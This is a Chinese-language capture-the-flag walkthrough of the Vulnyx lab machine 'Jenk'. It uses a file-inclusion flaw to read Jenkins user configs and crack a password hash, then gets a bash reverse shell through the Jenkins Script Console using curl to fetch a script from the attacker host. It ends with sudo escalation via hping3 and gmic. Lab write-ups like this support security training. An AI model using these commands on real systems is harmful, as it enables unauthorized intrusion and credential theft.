---
date: 2024-12-07T23:10:38+08:00
title : 'Vulnyx-Jenk'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sVC -O -p 22,80,8080 192.168.31.167 -o nmapscan/nmap_tcp
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 f0:e6:24:fb:9e:b0:7a:1a:bd:f7:b1:85:23:7f:b1:6f (RSA)
|   256 99:c8:74:31:45:10:58:b0:ce:cc:63:b4:7a:82:57:3d (ECDSA)
|_  256 60:da:3e:31:38:fa:b5:49:ab:48:c3:43:2c:9f:d1:32 (ED25519)
80/tcp   open  http    Apache httpd 2.4.56 ((Debian))
|_http-server-header: Apache/2.4.56 (Debian)
|_http-title: Apache2 Debian Default Page: It works
8080/tcp open  http    Jetty 10.0.13
|_http-server-header: Jetty(10.0.13)
|_http-title: Site doesn't have a title (text/html;charset=utf-8).
| http-robots.txt: 1 disallowed entry
|_/
MAC Address: 08:00:27:79:4E:5E (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ gobuster dir -u http://192.168.31.167/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,zip,txt
/index.html           (Status: 200) [Size: 10701]
/webcams              (Status: 301) [Size: 318] [--> http://192.168.31.167/webcams/]
```

访问 http://192.168.31.167/webcams/

下面是测试分别输出的三种情况：

```text
$ curl http://192.168.31.167/webcams/includecam.php?cam=cam1
<?xml version="1.0" encoding="UTF-8"?>
<camera>
  <hostname>cam1</hostname>
  <ipaddress>10.0.0.99</ipaddress>
  <port>8080</port>
  <password>c4m3r4</password>
</camera>

$ curl http://192.168.31.167/webcams/includecam.php?cam=/etc/passwd

$ curl http://192.168.31.167/webcams/cam1.xml
<?xml version="1.0" encoding="UTF-8"?>
<camera>
  <hostname>cam1</hostname>
  <ipaddress>10.0.0.99</ipaddress>
  <port>8080</port>
  <password>c4m3r4</password>
</camera>
```

通过进一步测试，我们加上URL编码的空格之类的并没有效果，我们无法绕过这个限制，该php功能应该是拼接一个.xml在url后面。

我们想到，jerkins的配置文件就是xml，所以我们可以进行直接读取jerkins的配置文件

常见的一些位置：

你可以添加一下users之类的递归

```text
config.xml
users.xml

/var/lib/jenkins/
/var/lib/jenkins/users
/var/lib/jenkins_home/
/home/<username>/jenkins/
/usr/share/jenkins/
/var/jenkins_home/users/<username>/

$ curl http://192.168.33.84/webcams/includecam.php?cam=/var/lib/jenkins/users/users
<?xml version='1.1' encoding='UTF-8'?>
<hudson.model.UserIdMapper>
  <version>1</version>
  <idToDirectoryNameMap class="concurrent-hash-map">
    <entry>
      <string>andrew</string>
      <string>andrew_15328478385288074167</string>
    </entry>
  </idToDirectoryNameMap>
</hudson.model.UserIdMapper>

username: andrew
```

根据网上关于jenkins的漏洞和配置文件的了解

https://blog.csdn.net/qq_34594929/article/details/136446671 Jenkins 任意文件读取(CVE-2024-23897)+后台用户密码提取哈希破解+反弹Shell 一条龙

```text
$ curl http://192.168.33.84/webcams/includecam.php?cam=/var/lib/jenkins/users/andrew_15328478385288074167/config
<?xml version='1.1' encoding='UTF-8'?>
<user>
  <version>10</version>
  <id>andrew</id>
  <fullName>Andrew Miler</fullName>
  <properties>
    <com.cloudbees.plugins.credentials.UserCredentialsProvider_-UserCredentialsProperty plugin="credentials@1268.v3f0d043d60e9">
      <domainCredentialsMap class="hudson.util.CopyOnWriteMap$Hash"/>
    </com.cloudbees.plugins.credentials.UserCredentialsProvider_-UserCredentialsProperty>
    <hudson.plugins.emailext.watching.EmailExtWatchAction_-UserProperty plugin="email-ext@2.99">
      <triggers/>
    </hudson.plugins.emailext.watching.EmailExtWatchAction_-UserProperty>
    <hudson.model.MyViewsProperty>
      <views>
        <hudson.model.AllView>
          <owner class="hudson.model.MyViewsProperty" reference="../../.."/>
          <name>all</name>
          <filterExecutors>false</filterExecutors>
          <filterQueue>false</filterQueue>
          <properties class="hudson.model.View$PropertyList"/>
        </hudson.model.AllView>
      </views>
    </hudson.model.MyViewsProperty>
    <org.jenkinsci.plugins.displayurlapi.user.PreferredProviderUserProperty plugin="display-url-api@2.3.7">
      <providerId>default</providerId>
    </org.jenkinsci.plugins.displayurlapi.user.PreferredProviderUserProperty>
    <hudson.model.PaneStatusProperties>
      <collapsed/>
    </hudson.model.PaneStatusProperties>
    <jenkins.security.seed.UserSeedProperty>
      <seed>df7162166260558b</seed>
    </jenkins.security.seed.UserSeedProperty>
    <hudson.search.UserSearchProperty>
      <insensitiveSearch>true</insensitiveSearch>
    </hudson.search.UserSearchProperty>
    <hudson.model.TimeZoneProperty/>
    <jenkins.model.experimentalflags.UserExperimentalFlagsProperty>
      <flags/>
    </jenkins.model.experimentalflags.UserExperimentalFlagsProperty>
    <hudson.security.HudsonPrivateSecurityRealm_-Details>
      <passwordHash>#jbcrypt:$2a$10$V.wxGyfowdGEVLvpQt5DROedmKKUp11g922/V.tb1xmi8eYe7rmzu</passwordHash>
    </hudson.security.HudsonPrivateSecurityRealm_-Details>
    <hudson.tasks.Mailer_-UserProperty plugin="mailer@457.v3f72cb_e015e5">
      <emailAddress>a.miller@vulnyx.com</emailAddress>
    </hudson.tasks.Mailer_-UserProperty>
    <jenkins.security.ApiTokenProperty>
      <tokenStore>
        <tokenList/>
      </tokenStore>
    </jenkins.security.ApiTokenProperty>
    <jenkins.security.LastGrantedAuthoritiesProperty>
      <roles>
        <string>authenticated</string>
      </roles>
      <timestamp>1689941739701</timestamp>
    </jenkins.security.LastGrantedAuthoritiesProperty>
  </properties>
</user>
```

获得hash: $2a$10$V.wxGyfowdGEVLvpQt5DROedmKKUp11g922/V.tb1xmi8eYe7rmzu

```text
$ john --wordlist=/usr/share/wordlists/rockyou.txt hash
andrew1          (?)

password: andrew1
```

访问 http://192.168.33.84:8080/ 并登录，选择下面的模块

找到 Script Console

可以看到成功的执行了命令

```text
$ echo 'bash -c "bash -i >& /dev/tcp/192.168.33.55/1234 0>&1"' > b.sh
```

本地起一个http，分别执行在执行台里执行

```text
println "curl http://192.168.33.55/b.sh 2>/dev/null -o /tmp/b.sh".execute().text
println "bash /tmp/b.sh".execute().text
```

这里最好放在/tmp目录下，放在本目录下执行会没有权限导致第二步执行失败

```text
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.33.55] from (UNKNOWN) [192.168.33.84] 56490
bash: no se puede establecer el grupo de proceso de terminal (329): Función ioctl no apropiada para el dispositivo
bash: no hay control de trabajos en este shell
jenkins@jenk:~$ id
id
uid=106(jenkins) gid=112(jenkins) grupos=112(jenkins)

jenkins@jenk:/home$ sudo -l
Matching Defaults entries for jenkins on jenk:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User jenkins may run the following commands on jenk:
    (andrew) NOPASSWD: /usr/sbin/hping3

jenkins@jenk:/home$ sudo -u andrew /usr/sbin/hping3
hping3> /bin/bash

andrew@jenk:~$ id
uid=1000(andrew) gid=1000(andrew) grupos=1000(andrew)

andrew@jenk:~$ cat user.txt
0210bf1feef973181bfff9a28e845f71

andrew@jenk:~$ sudo gmic exec bash
[gmic]-0./ Start G'MIC interpreter.
[gmic]-0./ Execute external command 'bash' in verbose mode.
root@jenk:/home/andrew# id
uid=0(root) gid=0(root) grupos=0(root)

root@jenk:~# cat root.txt
d02c2cc0136e5c3bcba433098f746e42
```
